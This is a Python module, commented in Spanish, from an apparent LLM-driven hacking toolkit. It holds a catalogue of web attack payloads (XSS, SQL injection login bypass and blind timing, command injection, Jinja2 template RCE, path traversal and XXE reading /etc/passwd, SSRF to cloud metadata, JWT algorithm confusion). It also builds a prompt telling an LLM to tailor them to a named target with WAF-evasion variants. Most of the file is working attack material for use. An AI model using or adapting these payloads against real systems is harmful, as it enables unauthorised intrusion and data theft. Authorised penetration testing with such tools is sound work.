"""
subagents/hacking_tools/skills/payload_gen/payload_gen.py
PayloadGenSkill — genera payloads adaptados al contexto del target.

Combina:
  - Biblioteca de payloads base (determinista) para contexto inicial.
  - LLM con personalidad payload_specialist para adaptación y bypass.

NO ejecuta payloads — los entrega a web_attack o al operador.
"""

from __future__ import annotations

from pathlib import Path

from services.llm.factory import BaseLLM, get_llm
from subagents.hacking_tools.personalities import build_personality


_SKILL_MD = (Path(__file__).parent / "SKILL.md").read_text(encoding="utf-8")


class PayloadGenSkill:
    """
    Skill de generación de payloads del subagente hacking_tools.

    Flujo:
        run(params)
          ├─ 1. Extrae contexto: vulns confirmadas, tecnologías, filtros
          ├─ 2. Selecciona payloads base del catálogo (_BASE_PAYLOADS)
          ├─ 3. _build_prompt() → LLM adapta al contexto específico
          └─ 4. LLM.generate_json() → payloads listos con WAF bypass
    """

    def __init__(self, llm: BaseLLM | None = None) -> None:
        self._llm    = llm or get_llm()
        self._system = build_personality("payload_specialist")

    async def run(self, params: dict) -> dict:
        """
        Genera payloads para las vulnerabilidades del target.

        Args:
            params: Dict con:
                - target (str)
                - vuln_types (list[str]): Tipos de vuln a explotar
                  (xss, sqli, cmdi, ssti, path_traversal, xxe, ssrf, jwt).
                - technologies (dict): Stack detectado en recon
                  (language, framework, db, os, waf).
                - findings (list[dict]): Hallazgos de vuln_analysis.
                - context (str): Contexto de sesión.

        Returns:
            Dict con payloads generados, notas de uso y metadata.
        """
        target      = params.get("target", "")
        vuln_types  = params.get("vuln_types", [])
        technologies= params.get("technologies", {})
        findings    = params.get("findings", [])
        context     = params.get("context", "")

        if not target:
            return _empty_result("No se proporcionó target.")

        # Inferir tipos de vuln desde los findings si no se pasaron
        if not vuln_types and findings:
            vuln_types = _infer_vuln_types(findings)

        if not vuln_types:
            vuln_types = ["xss", "sqli"]  # Default para análisis web genérico

        # Seleccionar payloads base del catálogo
        base_payloads = _select_base_payloads(vuln_types, technologies)

        prompt = _build_prompt(
            target       = target,
            vuln_types   = vuln_types,
            technologies = technologies,
            findings     = findings,
            base_payloads= base_payloads,
            context      = context,
        )

        result = self._llm.generate_json(
            prompt,
            system  = self._system,
            fallback= _empty_result("LLM no retornó JSON válido."),
        )

        result.setdefault("metadata", {}).update({
            "target":                   target,
            "vulnerabilities_targeted": vuln_types,
            "total_payloads":           len(result.get("output", {}).get("payloads", [])),
        })

        return result


# ═══════════════════════════════════════════════════════════
# CATÁLOGO DE PAYLOADS BASE
# ═══════════════════════════════════════════════════════════

_BASE_PAYLOADS: dict[str, list[dict]] = {
    "xss": [
        {"payload": "<script>alert(1)</script>",       "context": "Sin filtros",           "encoded": "%3Cscript%3Ealert%281%29%3C%2Fscript%3E"},
        {"payload": "<img src=x onerror=alert(1)>",    "context": "Tags script bloqueados","encoded": "%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E"},
        {"payload": "javascript:alert(1)",              "context": "Atributo href/src",     "encoded": "javascript%3Aalert%281%29"},
        {"payload": "'><svg onload=alert(1)>",          "context": "Dentro de atributo",   "encoded": "%27%3E%3Csvg+onload%3Dalert%281%29%3E"},
        {"payload": "\" autofocus onfocus=alert(1) \"", "context": "Bypass comillas dobles","encoded": None},
    ],
    "sqli": [
        {"payload": "' OR '1'='1",                     "context": "Auth bypass básico",    "db": "generic"},
        {"payload": "' OR 1=1--",                      "context": "Auth bypass con comment","db": "mysql/mssql"},
        {"payload": "' UNION SELECT NULL--",           "context": "UNION discovery",       "db": "generic"},
        {"payload": "' AND SLEEP(5)--",                "context": "Time-based blind",      "db": "mysql"},
        {"payload": "'; SELECT pg_sleep(5)--",         "context": "Time-based blind",      "db": "postgresql"},
        {"payload": "' AND 1=CONVERT(int,'a')--",      "context": "Error-based",           "db": "mssql"},
    ],
    "cmdi": [
        {"payload": "; id",                            "context": "Linux básico",          "os": "linux"},
        {"payload": "| id",                            "context": "Linux pipe",            "os": "linux"},
        {"payload": "& whoami",                        "context": "Windows básico",        "os": "windows"},
        {"payload": "`id`",                            "context": "Linux backtick",        "os": "linux"},
        {"payload": "$(id)",                           "context": "Linux subshell",        "os": "linux"},
        {"payload": "%0aid",                           "context": "Newline injection",     "os": "linux"},
    ],
    "ssti": [
        {"payload": "{{7*7}}",                         "context": "Jinja2/Twig detection", "framework": "generic"},
        {"payload": "{{config}}",                      "context": "Jinja2 config leak",   "framework": "jinja2"},
        {"payload": "{{''.__class__.__mro__[1].__subclasses__()}}", "context": "Jinja2 RCE", "framework": "jinja2"},
        {"payload": "${7*7}",                          "context": "FreeMarker/Velocity",  "framework": "java"},
        {"payload": "<%= 7*7 %>",                      "context": "ERB/JSP detection",    "framework": "ruby/java"},
    ],
    "path_traversal": [
        {"payload": "../../../etc/passwd",             "context": "Linux básico",          "os": "linux"},
        {"payload": "..%2F..%2F..%2Fetc%2Fpasswd",    "context": "URL encoded",           "os": "linux"},
        {"payload": "....//....//etc/passwd",          "context": "Double dot bypass",     "os": "linux"},
        {"payload": "..\\..\\..\\windows\\win.ini",    "context": "Windows básico",        "os": "windows"},
        {"payload": "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "context": "Double URL encode",     "os": "linux"},
    ],
    "xxe": [
        {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', "context": "Basic XXE Linux"},
        {"payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>', "context": "Basic XXE Windows"},
    ],
    "ssrf": [
        {"payload": "http://169.254.169.254/latest/meta-data/", "context": "AWS metadata"},
        {"payload": "http://localhost:6379/",                    "context": "Redis interno"},
        {"payload": "file:///etc/passwd",                        "context": "File read"},
        {"payload": "http://127.0.0.1:3306/",                   "context": "MySQL interno"},
    ],
    "jwt": [
        {"payload": "alg: none + empty signature",   "context": "Algorithm confusion"},
        {"payload": "HS256 with public key as secret","context": "RS256 to HS256 confusion"},
    ],
}


# ═══════════════════════════════════════════════════════════
# HELPERS
# ═══════════════════════════════════════════════════════════

def _select_base_payloads(
    vuln_types:   list[str],
    technologies: dict,
) -> dict[str, list[dict]]:
    """Selecciona payloads del catálogo relevantes para el contexto."""
    selected: dict[str, list[dict]] = {}
    os_hint = technologies.get("os", "").lower()
    db_hint = technologies.get("db", "").lower()

    for vtype in vuln_types:
        base = _BASE_PAYLOADS.get(vtype, [])
        if not base:
            continue

        # Filtrar por OS y DB si están disponibles
        filtered = [
            p for p in base
            if (not p.get("os")  or os_hint in p.get("os", ""))
            and (not p.get("db") or db_hint in p.get("db", "") or p.get("db") == "generic")
        ] or base  # Fallback a todos si el filtro queda vacío

        selected[vtype] = filtered[:5]  # Máximo 5 por tipo para no saturar el prompt

    return selected


def _infer_vuln_types(findings: list[dict]) -> list[str]:
    """Infiere tipos de vulnerabilidad desde los títulos de los hallazgos."""
    type_map = {
        "xss":            ["xss", "cross-site", "scripting"],
        "sqli":           ["sql", "injection", "sqli"],
        "cmdi":           ["command", "injection", "rce", "remote code"],
        "ssti":           ["ssti", "template", "injection"],
        "path_traversal": ["path", "traversal", "directory"],
        "xxe":            ["xxe", "xml", "external"],
        "ssrf":           ["ssrf", "server-side request"],
        "jwt":            ["jwt", "token", "authentication"],
    }
    detected: list[str] = []
    for finding in findings:
        title = finding.get("title", "").lower()
        desc  = finding.get("description", "").lower()
        text  = f"{title} {desc}"
        for vtype, keywords in type_map.items():
            if any(kw in text for kw in keywords) and vtype not in detected:
                detected.append(vtype)
    return detected or ["xss", "sqli"]


def _build_prompt(
    target:       str,
    vuln_types:   list[str],
    technologies: dict,
    findings:     list[dict],
    base_payloads:dict[str, list[dict]],
    context:      str,
) -> str:
    tech_block = "\n".join(
        f"  {k}: {v}" for k, v in technologies.items() if v
    ) or "  Stack no detectado — generar payloads genéricos."

    findings_block = "\n".join(
        f"  [{f.get('severity','?')}] {f.get('title','')}: {f.get('description','')[:100]}"
        for f in findings[:8]
    ) or "  Sin hallazgos previos especificados."

    payloads_block = ""
    for vtype, payloads in base_payloads.items():
        payloads_block += f"\n  {vtype.upper()}:\n"
        for p in payloads:
            payloads_block += f"    - {p['payload']} ({p.get('context','')})\n"

    context_block = f"\nContexto de sesión:\n{context}" if context else ""

    return f"""
Genera payloads de seguridad adaptados al target.

Target        : {target}
Tipos de vuln : {', '.join(vuln_types)}
Tecnologías   :
{tech_block}

Hallazgos confirmados:
{findings_block}

Payloads base del catálogo (adaptar al contexto):
{payloads_block}
{context_block}

Instrucciones:
1. Adapta los payloads base al stack tecnológico detectado.
2. Genera variantes con encoding para bypass de WAF si hay WAF detectado.
3. Ordena de menor a mayor impacto: detección → PoC → impacto real.
4. Para SQLi, adapta la sintaxis al motor de BD detectado.
5. Para CMDi, adapta al OS detectado (Linux vs Windows).
6. Incluye siempre el success_indicator para cada payload.

Genera el JSON siguiendo exactamente el formato del SKILL.md.
""".strip()


def _empty_result(reason: str = "") -> dict:
    return {
        "findings": [],
        "output": {
            "payloads":          [],
            "target_context":    "",
            "recommended_order": [],
        },
        "metadata": {"error": reason},
    }